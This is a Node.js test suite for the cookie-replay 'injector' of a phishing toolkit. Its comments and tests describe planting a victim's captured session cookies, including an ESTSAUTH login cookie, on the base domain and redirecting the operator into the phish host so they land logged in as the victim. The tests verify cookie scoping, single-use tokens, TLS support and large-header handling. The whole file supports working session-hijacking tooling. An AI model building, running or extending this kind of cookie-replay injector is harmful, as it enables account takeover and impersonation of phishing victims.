'use strict';

// The "open live session" injector: a one-shot endpoint that plants the captured
// jar and 302s into the phish host so the operator lands logged in as the victim.
// It must (a) carry the https port, (b) serve from the base domain so a
// `Domain=<base>` cookie is accepted, and (c) emit host-only cookies without a
// Domain attribute.

const test = require('node:test');
const assert = require('node:assert');
const http = require('node:http');

const { LiveSessionStore } = require('../src/main/export');

function get(url) {
  return new Promise((resolve, reject) => {
    http.get(url, (res) => {
      let body = ''; res.on('data', (d) => { body += d; });
      res.on('end', () => resolve({ status: res.statusCode, location: res.headers.location, body, setCookie: [].concat(res.headers['set-cookie'] || []) }));
    }).on('error', reject);
  });
}

test('live session plants every cookie and warms the target', async () => {
  const store = new LiveSessionStore();
  await store.start();
  const token = store.register({
    cookies: [
      { name: 'ESTSAUTH', value: 'v', domain: 'sable.test', path: '/', secure: true },
      { name: 'fpc', value: 'w', path: '/', secure: true, phishHost: 'login.sable.test' }
    ],
    targetUrl: 'https://login.sable.test:8443/'
  });

  const url = store.url(token);
  assert.ok(url.startsWith('http://'), 'loopback fallback stays plain http');

  const res = await get(url);
  assert.strictEqual(res.status, 200, 'an HTML warm-up page, not a bare 302');
  assert.match(res.body, /location\.replace\(/, 'the page navigates to the target itself');
  assert.match(res.body, /https:\/\/login\.sable\.test:8443\//, 'the target keeps the phish port');
  // The target also carries the planted jar's name list so the proxy can expire
  // stale cookies from a previous replay on the target host.
  assert.match(res.body, /__keep=ESTSAUTH%2Cfpc/, 'target carries the __keep list');
  assert.ok(res.setCookie.some((c) => c.startsWith('ESTSAUTH=v') && /Domain=sable\.test/i.test(c)), 'domain cookie is scoped to the base');
  assert.ok(res.setCookie.some((c) => c.startsWith('fpc=w') && !/Domain=/i.test(c)), 'host-only cookie carries no Domain');

  const again = await get(url);
  assert.strictEqual(again.status, 410, 'the token is single-use');
  await store.stop();
});

test('an expired token answers 410', async () => {
  let now = 1000;
  const store = new LiveSessionStore({ ttlMs: 100, clock: () => now });
  await store.start();
  const token = store.register({ cookies: [], targetUrl: 'https://login.sable.test/' });
  now += 5000;
  const res = await get(store.url(token));
  assert.strictEqual(res.status, 410);
  await store.stop();
});

test('a tls option makes the endpoint https (Secure cookies need it)', () => {
  const store = new LiveSessionStore({ tls: { key: 'k', cert: 'c' }, host: 'sable.test' });
  assert.ok(store.url('t').startsWith('https://sable.test:'));
});

// A long-lived lab accumulates a fat cookie jar and the browser sends all of it
// to the injector too; the 16 KB default made the one-shot link itself 431.
test('a fat cookie header does not 431 the injector', async () => {
  const store = new LiveSessionStore();
  await store.start();
  const token = store.register({ cookies: [{ name: 'x', value: 'y', path: '/', secure: true }], targetUrl: 'https://login.sable.test/' });
  const fat = Array.from({ length: 400 }, (_, i) => `esctx-${i}=${'a'.repeat(80)}`).join('; ');
  assert.ok(fat.length > 16384, 'test header must exceed the old cap');
  const u = new URL(store.url(token));
  const res = await new Promise((resolve, reject) => {
    const req = http.get({ host: u.hostname, port: u.port, path: u.pathname, headers: { cookie: fat } }, (r) => {
      r.resume();
      resolve({ status: r.statusCode });
    });
    req.on('error', reject);
  });
  assert.strictEqual(res.status, 200);
  await store.stop();
});
